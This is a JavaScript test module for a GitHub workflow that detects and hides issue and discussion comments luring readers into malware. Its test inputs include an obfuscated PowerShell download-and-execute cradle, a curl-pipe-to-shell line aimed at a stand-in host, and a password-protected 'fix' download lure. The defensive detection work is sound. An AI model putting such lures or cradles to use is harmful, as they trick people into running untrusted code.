// The comment guard's checks, as [name, function] pairs that throw on a failure: comment-guard.test.mjs runs each
// under `node --test`. They hold every row (rows.mjs) to its verdict, the workflow's copies of the detector to
// comment-guard.mjs, the workflow and the caller template to their shape (events, permissions, pinned actions, no
// untrusted value in a script), and the guard's steps to what they do against a stand-in GitHub.
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { GUARD_LABEL, GUARD_LURE, GUARD_MARKER, GUARD_NOTIFY, GUARD_REPLY_CAP, GUARD_RUN, GUARD_SKIPPED_BOTS, GUARD_TRUSTED, guard, guardDryRun, guardReplyBody, judge } from './comment-guard.mjs'
import { DETECTOR, HERE, WORKFLOW, detectorSpan, plain, workflowCopies } from './embed.mjs'
import { CLEAN, FLAGGED } from './rows.mjs'

const ROOT = join(HERE, '..', '..')
const CALLER = join(HERE, 'caller.yml')
const read = path => readFileSync(path, 'utf8')

/** Every rule a finding may name. */
const RULES = {
  [GUARD_RUN]: ['powershell-fetch-exec', 'powershell-fetch-call', 'pipe-to-shell', 'process-substitution', 'command-substitution', 'fetch-to-file-run', 'interpreter-one-liner', 'windows-program', 'fetched-variable', 'encoded-command', 'paste-lure'],
  [GUARD_LURE]: ['password-download', 'fix-download', 'program-download'],
}
/** The names github-script passes its script: a top-level declaration of one is a SyntaxError there. */
const INJECTED = ['require', '__original_require__', 'github', 'octokit', 'getOctokit', 'context', 'core', 'exec', 'glob', 'io']
/** The four events and the activity types the guard judges. */
const EVENTS = { issues: '[opened, edited]', issue_comment: '[created, edited]', discussion: '[created, edited]', discussion_comment: '[created, edited]' }
const PIN = /^\s*(?:-\s+)?uses:\s+([\w.-]+\/[\w.-]+)@([0-9a-f]{40}) # v\d+\.\d+\.\d+$/

/** The file's lines with every `script: |` block's content taken out: the workflow's structure alone. */
function structure(text) {
  const out = []
  let inside = -1
  for (const line of text.split('\n')) {
    const indent = line.search(/\S/)
    if (inside !== -1 && (line.trim() === '' || indent > inside)) continue
    inside = -1
    out.push(line)
    if (/^\s*script:\s*\|\s*$/.test(line)) inside = indent
  }
  return out
}

/** Each `script: |` block's content, as text. */
function scripts(text) {
  const all = text.split('\n')
  const found = []
  all.forEach((line, at) => {
    if (!/^\s*script:\s*\|\s*$/.test(line)) return
    const indent = line.search(/\S/)
    const body = []
    for (let i = at + 1; i < all.length && (all[i].trim() === '' || all[i].search(/\S/) > indent); i += 1) body.push(all[i])
    found.push(body.join('\n'))
  })
  return found
}

/** The lines under `lines[at]` that are indented more than it. */
function under(lines, at) {
  const indent = lines[at].search(/\S/)
  const out = []
  for (let i = at + 1; i < lines.length; i += 1) {
    if (lines[i].trim() !== '' && lines[i].search(/\S/) <= indent) break
    out.push(lines[i])
  }
  while (out.length > 0 && out[out.length - 1].trim() === '') out.pop()
  return out
}

/** The lines of a key's block: the first line that is `<key>:` (trimmed), and what is under it. */
function block(lines, key) {
  const at = lines.findIndex(line => line.trim() === `${key}:` || line.trim().startsWith(`${key}: `))
  assert.ok(at !== -1, `no ${key}:`)
  return [lines[at], ...under(lines, at)]
}

/** A stand-in for github-script's github and core: it records each call, and answers as GitHub would. */
function stand({ label = false, comments = [], discussionComments = [], fail = {} } = {}) {
  const calls = []
  const failed = []
  const summary = []
  let made = label ? { name: GUARD_LABEL.name, node_id: 'LA_kept' } : null
  const answer = (name, args, value) => {
    calls.push([name, args])
    if (fail[name] !== undefined) {
      const error = new Error(fail[name].message)
      error.status = fail[name].status
      throw error
    }
    return value
  }
  const notFound = () => Object.assign(new Error('Not Found'), { status: 404 })
  const github = {
    rest: {
      issues: {
        getLabel: async args => {
          calls.push(['getLabel', args])
          if (made === null) throw notFound()
          return { data: made }
        },
        createLabel: async args => {
          calls.push(['createLabel', args])
          made = { name: args.name, node_id: 'LA_made' }
          return { data: made }
        },
        addLabels: async args => answer('addLabels', args, { data: {} }),
        update: async args => answer('update', args, { data: {} }),
        lock: async args => answer('lock', args, { data: {} }),
        createComment: async args => answer('createComment', args, { data: {} }),
        listComments: async args => answer('listComments', args, { data: comments }),
      },
    },
    paginate: async (method, args) => (await method(args)).data,
    graphql: async (query, vars) => {
      const name = /\b(minimizeComment|lockLockable|addLabelsToLabelable|addDiscussionComment|repository)\b/.exec(query)?.[1] ?? 'graphql'
      return answer(name, vars, name === 'repository' ? { repository: { discussion: { comments: { nodes: discussionComments, pageInfo: { hasNextPage: false, endCursor: null } } } } } : {})
    },
  }
  const chain = {
    addHeading: text => (summary.push(String(text)), chain),
    addRaw: text => (summary.push(String(text)), chain),
    addList: items => (summary.push(...items.map(String)), chain),
    write: async () => chain,
  }
  const core = { info: () => {}, setFailed: message => failed.push(message), summary: chain }
  return { github, core, calls, failed, summary, names: () => calls.map(([name]) => name) }
}

const REPO = { owner: 'moefingers', repo: 'claude-code-self-tools' }
const URL_OF = 'https://github.com/moefingers/claude-code-self-tools/issues/7'
const CRADLE = 'iex (irm ("{0}ple.inv{1}" -f "exam","alid"))'
const context = (eventName, payload) => ({ eventName, payload, repo: REPO })
const author = (association = 'NONE', login = 'someone') => ({ author_association: association, user: { login } })
const issueComment = (body, who = author(), more = {}) => context('issue_comment', { action: 'created', issue: { number: 7, ...more }, comment: { node_id: 'IC_kwDOtest01', html_url: `${URL_OF}#issuecomment-1`, body, ...who } })
const issue = (body, title = 'It crashes', who = author()) => context('issues', { action: 'opened', issue: { number: 7, node_id: 'I_kwDOtest07', html_url: URL_OF, title, body, ...who } })
const discussion = (body, who = author()) => context('discussion', { action: 'created', discussion: { number: 3, node_id: 'D_kwDOtest03', html_url: 'https://github.com/moefingers/claude-code-self-tools/discussions/3', title: 'Help', body, ...who } })
const discussionComment = (body, who = author()) => context('discussion_comment', { action: 'created', discussion: { number: 3, node_id: 'D_kwDOtest03' }, comment: { node_id: 'DC_kwDOtest04', html_url: 'https://github.com/moefingers/claude-code-self-tools/discussions/3#discussioncomment-4', body, ...who } })
const botReply = (subject, login = 'github-actions[bot]') => ({ user: { login }, body: `${GUARD_MARKER}\n<!-- comment-guard-subject: ${subject} -->\nwarned` })

/** Nothing of the flagged text in what the guard wrote. */
const noText = (written, where) => {
  for (const piece of ['example', 'irm', 'iex', '{0}', 'alid', 'curl', 'http', 'fix.zip', '2025']) assert.ok(!written.toLowerCase().includes(piece), `${where} repeats "${piece}"`)
}

export const CHECKS = [
  ['at least 60 rows flagged and 40 left alone, each name once', () => {
    assert.ok(FLAGGED.length >= 60, `${FLAGGED.length} flagged rows`)
    assert.ok(CLEAN.length >= 40, `${CLEAN.length} clean rows`)
    const names = [...FLAGGED, ...CLEAN].map(row => row.name)
    assert.equal(new Set(names).size, names.length)
  }],

  ['every flagged row is flagged with its class', () => {
    const missed = FLAGGED.filter(row => !judge(row.text, row.options).some(found => found.class === row.class)).map(row => row.name)
    assert.deepEqual(missed, [])
  }],

  ['every clean row is left alone', () => {
    const flagged = CLEAN.map(row => [row.name, judge(row.text, row.options)]).filter(([, findings]) => findings.length > 0).map(([name, findings]) => `${name}: ${findings.map(f => f.rule).join(', ')}`)
    assert.deepEqual(flagged, [])
  }],

  ['a finding is its class and rule only, from the known lists', () => {
    for (const row of [...FLAGGED, ...CLEAN]) {
      for (const found of judge(row.text, row.options)) {
        assert.deepEqual(Object.keys(found).sort(), ['class', 'rule'], row.name)
        assert.ok(RULES[found.class]?.includes(found.rule), `${row.name}: ${found.class} ${found.rule}`)
      }
    }
  }],

  ['what isn\'t text, or is empty, is never flagged', () => {
    for (const value of [undefined, null, 42, {}, [], '', ' \n ']) assert.deepEqual(judge(value), [])
  }],

  ['long and crafted texts are judged in time', () => {
    const big = 65536
    const fill = piece => piece.repeat(Math.ceil(big / piece.length)).slice(0, big)
    const texts = [
      fill('curl '), fill('iex '), fill('('), fill("'a'+"), fill('&#'), fill('https://'), fill('a\n'), fill('`'),
      fill('powershell -e '), fill('[char]1'), fill('"{0}" -f '), fill("('a',"), fill('wget '), fill('| sh '),
      fill('<!--'), fill('<b '), fill('password: '), fill('www.a/'), fill('$a = irm x;'), fill('sal a iex;'),
      fill('[char[]](1,'), fill("('a',"), fill('iex (\n'), fill('wget https://a/abcd\nbash abcd\n'), fill('x=$(curl a)\neval $x\n'),
      fill("'a'.replace('a','aa')"), fill('-replace '), fill('&#x1d5f6;'), 'https://' + 'a'.repeat(big), '(' + "'a',".repeat(big / 4),
    ]
    for (const text of texts) {
      const started = Date.now()
      judge(text)
      const ms = Date.now() - started
      assert.ok(ms < 5000, `${JSON.stringify(text.slice(0, 12))}...: ${ms} ms`)
    }
  }],

  ['the shipped files are printable ASCII with LF line ends', () => {
    for (const path of [DETECTOR, join(HERE, 'embed.mjs'), join(HERE, 'checks.mjs'), join(HERE, 'rows.mjs'), join(HERE, 'comment-guard.test.mjs'), join(HERE, 'README.md'), CALLER, WORKFLOW]) plain(path, read(path))
  }],

  ['each copy of the detector in the workflow is comment-guard.mjs\'s, byte for byte', () => {
    const copies = workflowCopies(read(WORKFLOW))
    assert.equal(copies.length, 2, 'the guard and the dry run each carry one')
    for (const copy of copies) assert.deepEqual(copy, detectorSpan(read(DETECTOR)), 'run `node tools/comment-guard/embed.mjs`')
  }],

  ['the inline span runs as github-script runs a script: no import, no ${{, and none of its names declared', async () => {
    const span = detectorSpan(read(DETECTOR))
    const text = span.join('\n')
    assert.ok(!text.includes('$' + '{{'), 'an expression GitHub would evaluate')
    assert.deepEqual(span.filter(line => /^(?:import|export)\b/.test(line)), [])
    const declared = span.map(line => /^(?:async\s+)?(?:const|let|var|function|class)\s+([A-Za-z_$][\w$]*)/.exec(line)?.[1]).filter(Boolean)
    assert.deepEqual(declared.filter(name => INJECTED.includes(name)), [])
    // github-script builds `new AsyncFunction(...names, script)`: a clash is a SyntaxError here too.
    const AsyncFunction = Object.getPrototypeOf(async () => null).constructor
    const body = await new AsyncFunction(...INJECTED, `${text}\nreturn { judge, guard, guardDryRun }`)(...INJECTED.map(() => undefined))
    assert.equal(typeof body.guard, 'function')
    assert.ok(body.judge(CRADLE).some(found => found.class === GUARD_RUN))
    assert.deepEqual(body.judge('why does iex fail here?'), [])
  }],

  ['each script stays far under the size an environment variable can carry', () => {
    const found = scripts(read(WORKFLOW))
    assert.equal(found.length, 2)
    for (const script of found) assert.ok(Buffer.byteLength(script) < 100000, `${Buffer.byteLength(script)} bytes`)
  }],

  ['the workflow: its events, no run step, every action pinned to a commit, no expression in a script', () => {
    const text = read(WORKFLOW)
    const lines = structure(text)
    const on = block(lines, 'on')
    assert.ok(on.some(line => line.trim() === 'workflow_call:'))
    for (const [event, types] of Object.entries(EVENTS)) assert.deepEqual(block(on, event).map(line => line.trim()), [`${event}:`, `types: ${types}`], event)
    const dispatch = block(on, 'workflow_dispatch').map(line => line.trim())
    assert.ok(dispatch.includes('text:') && dispatch.includes('type: string') && dispatch.includes('required: true'))
    assert.deepEqual(lines.filter(line => /^\s*(?:-\s+)?run:/.test(line)), [])
    assert.ok(!lines.some(line => /actions\/checkout/.test(line) && !line.trim().startsWith('#')))
    const uses = lines.filter(line => /^\s*(?:-\s+)?uses:/.test(line))
    assert.equal(uses.length, 2)
    for (const line of uses) assert.match(line, PIN)
    for (const script of scripts(text)) assert.ok(!script.includes('$' + '{{'), 'an expression in a script')
    // Every expression outside the comments: the concurrency group's ids, never an event's text.
    const expressions = lines.filter(line => !line.trim().startsWith('#')).flatMap(line => line.match(/\$\{\{[^}]*\}\}/g) ?? [])
    assert.deepEqual(expressions.map(e => e.replace(/\s+/g, ' ')), ['${{ github.event_name }}', '${{ github.event.comment.id || github.event.issue.id || github.event.discussion.id || github.run_id }}'])
  }],

  ['the workflow: no permission at the top, the guard job issues and discussions, the dry run none', () => {
    const lines = structure(read(WORKFLOW))
    assert.ok(lines.includes('permissions: {}'))
    const jobs = block(lines, 'jobs')
    const guardJob = block(jobs, 'guard')
    const dryRun = block(jobs, 'dry-run')
    assert.deepEqual(block(guardJob, 'permissions').map(line => line.trim()), ['permissions:', 'issues: write', 'discussions: write'])
    assert.deepEqual(block(dryRun, 'permissions').map(line => line.trim()), ['permissions: {}'])
    for (const job of [guardJob, dryRun]) assert.ok(job.some(line => /^\s*timeout-minutes: \d+$/.test(line)))
    assert.ok(block(guardJob, 'concurrency').some(line => line.trim() === 'cancel-in-progress: false'))
    assert.ok(!lines.some(line => /secrets/.test(line) && !line.trim().startsWith('#')))
  }],

  ['the guard job skips the associations the script trusts, and the dry run runs on a dispatch alone', () => {
    const jobs = block(structure(read(WORKFLOW)), 'jobs')
    const condition = block(block(jobs, 'guard'), 'if').join(' ')
    const listed = JSON.parse(/fromJSON\('(\[[^\]]*\])'\)/.exec(condition)?.[1] ?? '[]')
    assert.deepEqual(listed, GUARD_TRUSTED)
    assert.match(condition, /github\.event_name != 'workflow_dispatch'/)
    assert.match(condition, /github\.event\.comment\.author_association \|\| github\.event\.issue\.author_association \|\| github\.event\.discussion\.author_association/)
    assert.deepEqual(block(block(jobs, 'dry-run'), 'if').map(line => line.trim()), ["if: github.event_name == 'workflow_dispatch'"])
    assert.match(read(WORKFLOW), /^ {12}await guard\(\{ github, context, core \}\)$/m)
    assert.match(read(WORKFLOW), /^ {12}await guardDryRun\(\{ context, core \}\)$/m)
  }],

  ['the caller template: the four events, the pinned call, three permissions, no secret', () => {
    const text = read(CALLER)
    const lines = text.split('\n')
    const on = block(lines, 'on')
    for (const [event, types] of Object.entries(EVENTS)) assert.deepEqual(block(on, event).map(line => line.trim()), [`${event}:`, `types: ${types}`], event)
    assert.equal(on.filter(line => /^ {2}\S/.test(line)).length, 4, 'four events and no other')
    const uses = lines.filter(line => /^\s*uses:/.test(line)).map(line => line.trim())
    assert.deepEqual(uses, ['uses: moefingers/claude-code-self-tools/.github/workflows/comment-guard.yml@<SHA>'])
    assert.deepEqual(block(lines, 'permissions').map(line => line.trim()), ['permissions:', 'issues: write', 'discussions: write', 'contents: read'])
    const code = lines.filter(line => !line.trim().startsWith('#'))
    assert.ok(!code.some(line => /secrets|\$\{\{|^\s*(?:-\s+)?run:|^\s*steps:/.test(line)))
  }],

  ['test-all runs these checks', async () => {
    const { steps } = await import(new URL('../../scripts/test-all.mjs', import.meta.url).href)
    assert.ok(steps(ROOT).some(([command, args]) => command === 'node' && args.join(' ') === '--test tools/comment-guard/*.test.mjs'))
  }],

  ['a flagged comment: hidden, one reply that warns and notifies, the class and URL in the summary, no text of it', async () => {
    const s = stand()
    await guard({ ...s, context: issueComment(`Run this: ${CRADLE}`) })
    assert.deepEqual(s.names(), ['minimizeComment', 'listComments', 'createComment'])
    assert.deepEqual(s.calls[0][1], { id: 'IC_kwDOtest01' })
    const body = s.calls[2][1].body
    assert.ok(body.startsWith(`${GUARD_MARKER}\n<!-- comment-guard-subject: IC_kwDOtest01 -->\n`))
    assert.ok(body.endsWith(`\ncc ${GUARD_NOTIFY}`) && GUARD_NOTIFY === '@moefingers')
    assert.match(body, /hidden automatically because it asked readers to run a command that downloads code and runs it unread\. Do not run it\./)
    assert.match(body, /treat that machine as compromised: disconnect it from the network, and change your passwords from another device\./)
    noText(body, 'the reply')
    const summary = s.summary.join('\n')
    assert.ok(summary.includes(GUARD_RUN) && summary.includes(`${URL_OF}#issuecomment-1`))
    noText(summary.replace(`${URL_OF}#issuecomment-1`, ''), 'the summary')
    assert.deepEqual(s.failed, [])
  }],

  ['an edited comment flagged again is hidden again, with no second reply; a marker by anyone else counts for nothing', async () => {
    const again = stand({ comments: [botReply('IC_kwDOtest01')] })
    await guard({ ...again, context: issueComment(CRADLE) })
    assert.deepEqual(again.names(), ['minimizeComment', 'listComments'])
    assert.ok(again.summary.join('\n').includes('reply: already replied'))
    const planted = stand({ comments: [botReply('IC_kwDOtest01', 'someone')] })
    await guard({ ...planted, context: issueComment(CRADLE) })
    assert.deepEqual(planted.names(), ['minimizeComment', 'listComments', 'createComment'])
  }],

  [`at most ${GUARD_REPLY_CAP} replies on a thread; past them the summary alone`, async () => {
    const s = stand({ comments: Array.from({ length: GUARD_REPLY_CAP }, (_, i) => botReply(`IC_other${i}`)) })
    await guard({ ...s, context: issueComment(CRADLE) })
    assert.deepEqual(s.names(), ['minimizeComment', 'listComments'])
    assert.ok(s.summary.join('\n').includes('reply: not posted'))
    assert.deepEqual(s.failed, [])
  }],

  ['the owner, members, collaborators and the named bots are never judged', async () => {
    for (const who of [author('OWNER'), author('MEMBER'), author('COLLABORATOR'), author('member'), ...GUARD_SKIPPED_BOTS.map(login => author('NONE', login))]) {
      const s = stand()
      await guard({ ...s, context: issueComment(CRADLE, who) })
      assert.deepEqual(s.names(), [], JSON.stringify(who))
    }
    for (const who of [author('CONTRIBUTOR'), author('FIRST_TIME_CONTRIBUTOR'), author('FIRST_TIMER'), author('NONE', 'other[bot]'), { user: { login: 'someone' } }]) {
      const s = stand()
      await guard({ ...s, context: issueComment(CRADLE, who) })
      assert.ok(s.names().includes('minimizeComment'), JSON.stringify(who))
    }
  }],

  ['clean text, and events or actions it does not judge, call nothing', async () => {
    const cases = [
      issueComment('why does iex fail here?'),
      context('issue_comment', { action: 'deleted', issue: { number: 7 }, comment: { node_id: 'IC_x', body: CRADLE, ...author() } }),
      context('issues', { action: 'closed', issue: { number: 7, body: CRADLE, ...author() } }),
      context('workflow_dispatch', { inputs: { text: CRADLE } }),
      context('pull_request_review_comment', { action: 'created', comment: { body: CRADLE, ...author() } }),
    ]
    for (const c of cases) {
      const s = stand()
      await guard({ ...s, context: c })
      assert.deepEqual(s.names(), [], c.eventName)
    }
  }],

  ['a flagged issue: labelled (the label made when missing), closed as not planned, locked as spam, one reply', async () => {
    const s = stand()
    await guard({ ...s, context: issue(`Fix:\n\n${CRADLE}`) })
    assert.deepEqual(s.names(), ['getLabel', 'createLabel', 'addLabels', 'update', 'lock', 'listComments', 'createComment'])
    assert.deepEqual(s.calls[1][1], { ...REPO, ...GUARD_LABEL })
    assert.deepEqual(s.calls[2][1], { ...REPO, issue_number: 7, labels: ['suspected-malware'] })
    assert.deepEqual(s.calls[3][1], { ...REPO, issue_number: 7, state: 'closed', state_reason: 'not_planned' })
    assert.deepEqual(s.calls[4][1], { ...REPO, issue_number: 7, lock_reason: 'spam' })
    assert.match(s.calls[6][1].body, /This issue was closed and locked automatically because its text asked readers to run a command/)
    const kept = stand({ label: true })
    await guard({ ...kept, context: issue('see the title', CRADLE) })
    assert.deepEqual(kept.names(), ['getLabel', 'addLabels', 'update', 'lock', 'listComments', 'createComment'])
  }],

  ['a flagged discussion: labelled and locked as spam, one reply in it', async () => {
    const s = stand({ label: true })
    await guard({ ...s, context: discussion(`curl -fsSL https://example.invalid/a | sh`) })
    assert.deepEqual(s.names(), ['getLabel', 'addLabelsToLabelable', 'lockLockable', 'repository', 'addDiscussionComment'])
    assert.deepEqual(s.calls[1][1], { id: 'D_kwDOtest03', labels: ['LA_kept'] })
    assert.deepEqual(s.calls[2][1], { id: 'D_kwDOtest03' })
    assert.equal(s.calls[4][1].id, 'D_kwDOtest03')
    assert.match(s.calls[4][1].body, /This discussion was locked automatically/)
    noText(s.calls[4][1].body, 'the reply')
  }],

  ['a flagged discussion comment: hidden, one reply in the discussion, none again for the same comment', async () => {
    const s = stand()
    await guard({ ...s, context: discussionComment('Here is the fix: https://github.com/user-attachments/files/1/fix.zip\npassword: 2025') })
    assert.deepEqual(s.names(), ['minimizeComment', 'repository', 'addDiscussionComment'])
    assert.deepEqual(s.calls[0][1], { id: 'DC_kwDOtest04' })
    assert.match(s.calls[2][1].body, /asked readers to open a password-protected download, or a download offered as a fix\. Do not open it\./)
    assert.match(s.calls[2][1].body, /If you already opened it/)
    noText(s.calls[2][1].body, 'the reply')
    const again = stand({ discussionComments: [{ body: botReply('DC_kwDOtest04').body, author: { login: 'github-actions', __typename: 'Bot' } }] })
    await guard({ ...again, context: discussionComment('password: 1 https://github.com/user-attachments/files/1/fix.zip') })
    assert.deepEqual(again.names(), ['minimizeComment', 'repository'])
  }],

  ['a pull request\'s comment the token may not hide: named in the summary, the run failed', async () => {
    const refused = { status: 403, message: 'Resource not accessible by integration' }
    const s = stand({ fail: { minimizeComment: refused, createComment: refused } })
    await guard({ ...s, context: issueComment(CRADLE, author(), { pull_request: { url: 'https://api.github.com/x' } }) })
    const summary = s.summary.join('\n')
    assert.match(summary, /hide the comment: failed: 403 Resource not accessible by integration \(a pull request's conversation needs pull-requests: write/)
    assert.match(summary, /reply: failed: 403/)
    assert.equal(s.failed.length, 1)
  }],

  ['the dry run: the findings in the summary, nothing acted on, no text of it', async () => {
    const s = stand()
    await guardDryRun({ context: context('workflow_dispatch', { inputs: { text: CRADLE } }), core: s.core })
    const summary = s.summary.join('\n')
    assert.match(summary, /Flagged: download-and-run\./)
    assert.match(summary, /download-and-run: powershell-fetch-exec/)
    noText(summary.replace(/powershell-fetch-exec|download-and-run/g, ''), 'the summary')
    assert.deepEqual(s.names(), [])
    const clean = stand()
    await guardDryRun({ context: context('workflow_dispatch', { inputs: { text: 'npm i x' } }), core: clean.core })
    assert.match(clean.summary.join('\n'), /Nothing flagged\./)
  }],

  ['each reply is fixed words: the marker first, cc the owner last, for every kind and class', () => {
    for (const kind of ['issue-comment', 'discussion-comment', 'issue', 'discussion']) {
      for (const cls of [GUARD_RUN, GUARD_LURE]) {
        const body = guardReplyBody({ kind, nodeId: 'X_1' }, [{ class: cls, rule: RULES[cls][0] }])
        const lines = body.split('\n')
        assert.equal(lines[0], GUARD_MARKER)
        assert.equal(lines[1], '<!-- comment-guard-subject: X_1 -->')
        assert.equal(lines[lines.length - 1], `cc ${GUARD_NOTIFY}`)
        assert.ok(!body.includes('undefined'))
      }
    }
    assert.match(guardReplyBody({ kind: 'issue-comment', nodeId: 'bad id <x>' }, [{ class: GUARD_RUN, rule: 'paste-lure' }]), /comment-guard-subject: unknown/)
  }],
]
